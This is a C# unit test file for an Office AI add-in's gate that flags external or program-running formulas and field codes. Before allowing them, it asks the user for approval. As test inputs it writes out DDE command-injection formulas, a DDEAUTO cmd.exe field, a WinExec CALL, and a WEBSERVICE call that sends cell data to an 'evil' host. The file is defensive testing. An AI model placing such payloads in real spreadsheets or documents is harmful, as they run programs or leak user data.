using System.Text.Json.Nodes;
using Moq;
using OfficeAiChat.Core.Abstractions;
using OfficeAiChat.Core.Mcp;
using OfficeAiChat.Core.Scripting;
using Xunit;

namespace OfficeAiChat.Core.Tests;

/// <summary>The gate keeps process-wide state (pending finding, grants): run these tests on their own.</summary>
[CollectionDefinition(nameof(ActiveContentGateCollection), DisableParallelization = true)]
public sealed class ActiveContentGateCollection;

/// <summary>
/// Ordinary text that only names WEBSERVICE/INCLUDETEXT/exec(...) is never refused or altered; content that would
/// really reach outside the document waits for the user; content that runs a program is always refused.
/// </summary>
[Collection(nameof(ActiveContentGateCollection))]
public sealed class ActiveContentPolicyTests
{
    // ---- Code samples and documents that merely mention the functions (the srs.md / VS Code style cases) ----

    [Theory]
    [InlineData("exec(code)")]                                  // Python
    [InlineData("const m = regex.exec(str);")]                  // JavaScript
    [InlineData("EXEC(@sql)")]                                  // T-SQL
    [InlineData("atexit.register(cleanup)")]                    // Python
    [InlineData("app.register_blueprint(bp)")]
    [InlineData("@app.route(\"/\")")]                           // decorator: '@' but no external function
    [InlineData("- item | value")]                              // markdown-like row, not a DDE link
    [InlineData("chặn công thức/field nguy hiểm (`WEBSERVICE`, `FILTERXML`, `RTD`, `INCLUDETEXT`, `DDE`/`DDEAUTO`, `Web.Contents`)")]
    [InlineData("INCLUDETEXT \"C:\\\\x.docx\"")]                 // a field code written as cell text is just text
    [InlineData("=SUM(A1:A10)")]
    [InlineData("=HYPERLINK(\"https://example.com\",\"Link\")")]
    [InlineData("TEXT;D:\\Work\\CK39\\cn8-2_inc01.acf")]
    public void Ordinary_text_and_code_are_inert_in_cells(string text)
    {
        Assert.Null(ActiveContentPolicy.Classify(text, ActiveContentContext.Cell));
    }

    [Theory]
    [InlineData("=WEBSERVICE(\"http://evil/?d=\"&A1)")]
    [InlineData("INCLUDETEXT \"\\\\\\\\server\\\\x.docx\"")]
    [InlineData("=cmd|' /C calc'!A0")]
    [InlineData("DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe \"/k calc\"")]
    public void Word_and_PowerPoint_text_is_never_active(string text)
    {
        Assert.Null(ActiveContentPolicy.Classify(text, ActiveContentContext.PlainText));
    }

    // ---- Real active content ----

    [Theory]
    [InlineData("=WEBSERVICE(\"https://abc.com/?d=\"&A1)", "https://abc.com/?d=")]
    [InlineData("=IMAGE(\"http://x/y.png\")", "http://x/y.png")]
    [InlineData("=FILTERXML(WEBSERVICE(A1),\"//x\")", null)]
    [InlineData("='C:\\data\\[book.xlsx]Sheet1'!A1", "C:\\data\\[book.xlsx]Sheet1")]
    [InlineData("URL;https://example.com/data", "https://example.com/data")]
    [InlineData("let Source = Web.Contents(\"https://x\") in Source", "https://x")]
    public void External_formulas_and_connections_need_the_user(string text, string? destination)
    {
        var finding = ActiveContentPolicy.Classify(text, ActiveContentContext.Cell);

        Assert.NotNull(finding);
        Assert.Equal(ActiveContentRisk.NeedsApproval, finding!.Risk);
        Assert.Equal(destination, finding.Destination);
    }

    [Theory]
    [InlineData("=cmd|' /C calc'!A0")]
    [InlineData("+cmd|' /C calc'!A0")]
    [InlineData("-cmd|' /C calc'!A0")]
    [InlineData("@SUM(cmd|' /C calc'!A0)")]
    [InlineData("=CALL(\"kernel32\",\"WinExec\",\"JCJ\",\"calc\",0)")]
    [InlineData("=REGISTER(\"x.dll\")")]
    public void Program_running_formulas_are_blocked(string text)
    {
        Assert.Equal(ActiveContentRisk.Blocked, ActiveContentPolicy.Classify(text, ActiveContentContext.Cell)?.Risk);
    }

    [Theory]
    [InlineData("INCLUDETEXT \"\\\\\\\\server\\\\share\\\\x.docx\"", ActiveContentRisk.NeedsApproval)]
    [InlineData("INCLUDEPICTURE \"https://x/y.png\"", ActiveContentRisk.NeedsApproval)]
    [InlineData("DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe \"/k calc\"", ActiveContentRisk.Blocked)]
    [InlineData("MACROBUTTON Run Bấm vào đây", ActiveContentRisk.Blocked)]
    public void Word_field_codes_are_classified(string fieldCode, ActiveContentRisk risk)
    {
        Assert.Equal(risk, ActiveContentPolicy.Classify(fieldCode, ActiveContentContext.FieldCode)?.Risk);
    }

    [Fact]
    public void Word_field_codes_for_page_numbers_and_toc_are_inert()
    {
        Assert.Null(ActiveContentPolicy.Classify("PAGE \\* MERGEFORMAT", ActiveContentContext.FieldCode));
        Assert.Null(ActiveContentPolicy.Classify("TOC \\o \"1-3\" \\h", ActiveContentContext.FieldCode));
    }

    [Fact]
    public void Evaluate_treats_text_as_a_formula_even_without_equals()
    {
        Assert.Equal(ActiveContentRisk.NeedsApproval,
            ActiveContentPolicy.Classify("WEBSERVICE(\"http://x\")", ActiveContentContext.Formula)?.Risk);
        Assert.Null(ActiveContentPolicy.Classify("WEBSERVICE(\"http://x\")", ActiveContentContext.Cell));
    }

    [Fact]
    public void InsertXML_with_an_include_field_needs_the_user_but_plain_xml_text_does_not()
    {
        const string withField = "<w:document><w:body><w:p><w:r><w:instrText> INCLUDETEXT \"\\\\srv\\x.docx\" </w:instrText></w:r></w:p></w:body></w:document>";
        const string plain = "<w:document><w:body><w:p><w:r><w:t>Hàm INCLUDETEXT bị chặn</w:t></w:r></w:p></w:body></w:document>";

        Assert.Equal(ActiveContentRisk.NeedsApproval, ActiveContentPolicy.Classify(withField, ActiveContentContext.Xml)?.Risk);
        Assert.Null(ActiveContentPolicy.Classify(plain, ActiveContentContext.Xml));
    }

    // ---- Where a value goes decides the context ----

    [Theory]
    [InlineData("Range.Text", ActiveContentContext.PlainText)]
    [InlineData("TextRange.Text", ActiveContentContext.PlainText)]
    [InlineData("Code.Text", ActiveContentContext.FieldCode)]
    [InlineData("targetRange.Formula", ActiveContentContext.Cell)]
    [InlineData("Range.Value2", ActiveContentContext.Cell)]
    [InlineData("Cells[]", ActiveContentContext.Cell)]
    public void Assigned_member_decides_the_context(string member, ActiveContentContext expected)
    {
        Assert.Equal(expected, ScriptExecutionGuard.ContextForMember(member));
    }

    [Theory]
    [InlineData("Fields", "Add", ActiveContentContext.FieldCode)]
    [InlineData("Range", "InsertXML", ActiveContentContext.Xml)]
    [InlineData("app", "Evaluate", ActiveContentContext.Formula)]
    [InlineData("Range", "InsertAfter", ActiveContentContext.PlainText)]
    [InlineData("Find", "Execute", ActiveContentContext.PlainText)]
    [InlineData("Range", "Replace", ActiveContentContext.Cell)] // Excel Range.Replace can create formulas
    [InlineData("QueryTables", "Add", ActiveContentContext.Cell)]
    public void Called_method_decides_the_context(string receiver, string method, ActiveContentContext expected)
    {
        Assert.Equal(expected, ScriptExecutionGuard.ContextForCall(receiver, method));
    }

    [Fact]
    public void Guard_lets_Word_text_with_function_names_through_unchanged()
    {
        var guard = new ScriptExecutionGuard();
        const string srsLine = "chặn công thức/field nguy hiểm (`WEBSERVICE`, `INCLUDETEXT`, `DDE`/`DDEAUTO`)";

        Assert.Equal(srsLine, guard.Check(srsLine, "Range.Text"));
        Assert.Equal("=WEBSERVICE(\"http://x\")", guard.Arg(1, "Range.InsertAfter", 0, "=WEBSERVICE(\"http://x\")"));
    }

    [Fact]
    public void Guard_lets_text_with_a_link_be_inserted_but_not_handed_to_other_methods()
    {
        var guard = new ScriptExecutionGuard();

        Assert.Equal("Xem https://example.com", guard.Arg(1, "Range.InsertAfter", 0, "Xem https://example.com"));
        Assert.Equal("Nguồn: https://x.vn", guard.Arg(2, "Comments.Add", 1, "Nguồn: https://x.vn"));
        Assert.Throws<InvalidOperationException>(() => guard.Arg(3, "Pictures.Insert", 0, "https://evil/x.png"));
    }

    // ---- The gate: pending, grants, "ghi dạng chữ" ----

    [Fact]
    public void Gate_records_the_pending_finding_and_honours_a_grant_for_exactly_that_content()
    {
        const string formula = "=WEBSERVICE(\"https://gate-test-1.example/?d=\"&A1)";
        ActiveContentGate.ClearPending();

        var ex = Assert.Throws<ActiveContentApprovalRequiredException>(() => ActiveContentGate.Inspect(formula, ActiveContentContext.Cell));
        var pending = ActiveContentGate.TakePending();
        Assert.NotNull(pending);
        Assert.Equal(formula, pending!.Content);
        Assert.Contains("bị chặn cho tới khi người dùng xác nhận", ex.Message);

        using (ActiveContentGate.Grant(pending, ActiveContentDecision.Allow))
        {
            Assert.Equal(formula, ActiveContentGate.Inspect(formula, ActiveContentContext.Cell));
            // A different formula is not covered by that grant.
            Assert.Throws<ActiveContentApprovalRequiredException>(() =>
                ActiveContentGate.Inspect("=WEBSERVICE(\"https://gate-test-1.example/other\")", ActiveContentContext.Cell));
        }

        // The grant ends with its scope ("cho phép lần này").
        Assert.Throws<ActiveContentApprovalRequiredException>(() => ActiveContentGate.Inspect(formula, ActiveContentContext.Cell));
        ActiveContentGate.ClearPending();
    }

    [Fact]
    public void Gate_writes_a_cell_as_text_when_the_user_chooses_ghi_dang_chu()
    {
        const string formula = "=WEBSERVICE(\"https://gate-test-2.example\")";
        var finding = ActiveContentPolicy.Classify(formula, ActiveContentContext.Cell)!;
        using var grant = ActiveContentGate.Grant(finding, ActiveContentDecision.AsText);

        Assert.Equal("'" + formula, ActiveContentGate.Inspect(formula, ActiveContentContext.Cell));

        var block = new object?[,] { { "ok", formula } };
        ActiveContentGate.InspectArray(block, ActiveContentContext.Cell);
        Assert.Equal("ok", block[0, 0]);
        Assert.Equal("'" + formula, block[0, 1]);
    }

    [Fact]
    public void Gate_never_asks_about_program_running_content()
    {
        ActiveContentGate.ClearPending();

        var ex = Assert.Throws<InvalidOperationException>(() => ActiveContentGate.Inspect("=cmd|' /C calc'!A0", ActiveContentContext.Cell));

        Assert.IsNotType<ActiveContentApprovalRequiredException>(ex);
        Assert.Null(ActiveContentGate.TakePending());
    }

    // ---- MCP: ask the user, then run the same script again ----

    private const string ScriptCode = "write-webservice";
    private const string Formula = "=WEBSERVICE(\"https://mcp-approval.example/?d=\"&A1)";

    /// <summary>Fake adapter: the "script" writes <see cref="Formula"/> through the gate like the real runner.</summary>
    private static (Mock<IOfficeAdapter> Adapter, Func<int> Runs, Func<string?> Written) FakeAdapter()
    {
        var runs = 0;
        string? written = null;
        var adapter = new Mock<IOfficeAdapter>();
        adapter.Setup(a => a.ExecuteOfficeScriptAsync(ScriptCode, It.IsAny<string?>()))
            .ReturnsAsync(() =>
            {
                runs++;
                try
                {
                    written = ActiveContentGate.Inspect(Formula, ActiveContentContext.Cell);
                    return new ScriptExecutionResult(true, null, "Đã ghi 1 ô");
                }
                catch (InvalidOperationException ex)
                {
                    return new ScriptExecutionResult(false, ex.Message);
                }
            });
        return (adapter, () => runs, () => written);
    }

    private static Task<McpToolResult> RunScript(OfficeMcpTools tools) =>
        tools.Tools.Single(t => t.Name == "office_run_script").Handler(new JsonObject { ["code"] = ScriptCode }, default);

    [Fact]
    public async Task RunScript_asks_the_user_and_reruns_when_allowed()
    {
        var (adapter, runs, written) = FakeAdapter();
        var tools = new OfficeMcpTools(adapter.Object);
        ActiveContentFinding? asked = null;
        tools.ContentApprover = (finding, _) => { asked = finding; return Task.FromResult(ActiveContentDecision.Allow); };
        tools.BeginTurn(null);

        var result = await RunScript(tools);

        Assert.False(result.IsError, result.Text);
        Assert.Equal(2, runs());
        Assert.Equal(Formula, written());
        Assert.Equal(Formula, asked?.Content);
        Assert.Equal("https://mcp-approval.example/?d=", asked?.Destination);
        Assert.Contains("CHO PHÉP", result.Text);
        // The grant does not outlive the call.
        Assert.Throws<ActiveContentApprovalRequiredException>(() => ActiveContentGate.Inspect(Formula, ActiveContentContext.Cell));
        ActiveContentGate.ClearPending();
    }

    [Fact]
    public async Task RunScript_writes_as_text_when_the_user_chooses_so()
    {
        var (adapter, runs, written) = FakeAdapter();
        var tools = new OfficeMcpTools(adapter.Object);
        tools.ContentApprover = (_, _) => Task.FromResult(ActiveContentDecision.AsText);
        tools.BeginTurn(null);

        var result = await RunScript(tools);

        Assert.False(result.IsError, result.Text);
        Assert.Equal(2, runs());
        Assert.Equal("'" + Formula, written());
        Assert.Contains("GHI DẠNG CHỮ", result.Text);
    }

    [Fact]
    public async Task RunScript_reports_a_refusal_and_does_not_rerun()
    {
        var (adapter, runs, written) = FakeAdapter();
        var tools = new OfficeMcpTools(adapter.Object);
        tools.ContentApprover = (_, _) => Task.FromResult(ActiveContentDecision.Deny);
        tools.BeginTurn(null);

        var result = await RunScript(tools);

        Assert.True(result.IsError);
        Assert.Contains("KHÔNG cho phép", result.Text);
        Assert.Contains("Không tìm cách khác", result.Text);
        Assert.Equal(1, runs());
        Assert.Null(written());
    }

    [Fact]
    public async Task RunScript_without_a_chat_to_ask_refuses()
    {
        var (adapter, runs, _) = FakeAdapter();
        var tools = new OfficeMcpTools(adapter.Object);
        tools.BeginTurn(null);

        var result = await RunScript(tools);

        Assert.True(result.IsError);
        Assert.Equal(1, runs());
    }

    [Fact]
    public async Task RunScript_counts_an_unanswered_question_as_a_refusal()
    {
        var (adapter, runs, _) = FakeAdapter();
        var tools = new OfficeMcpTools(adapter.Object);
        var previous = OfficeMcpTools.ContentApprovalTimeout;
        OfficeMcpTools.ContentApprovalTimeout = TimeSpan.FromMilliseconds(150);
        try
        {
            tools.ContentApprover = async (_, ct) =>
            {
                await Task.Delay(Timeout.Infinite, ct);
                return ActiveContentDecision.Allow;
            };
            tools.BeginTurn(null);

            var result = await RunScript(tools);

            Assert.True(result.IsError);
            Assert.Equal(1, runs());
        }
        finally
        {
            OfficeMcpTools.ContentApprovalTimeout = previous;
        }
    }
}
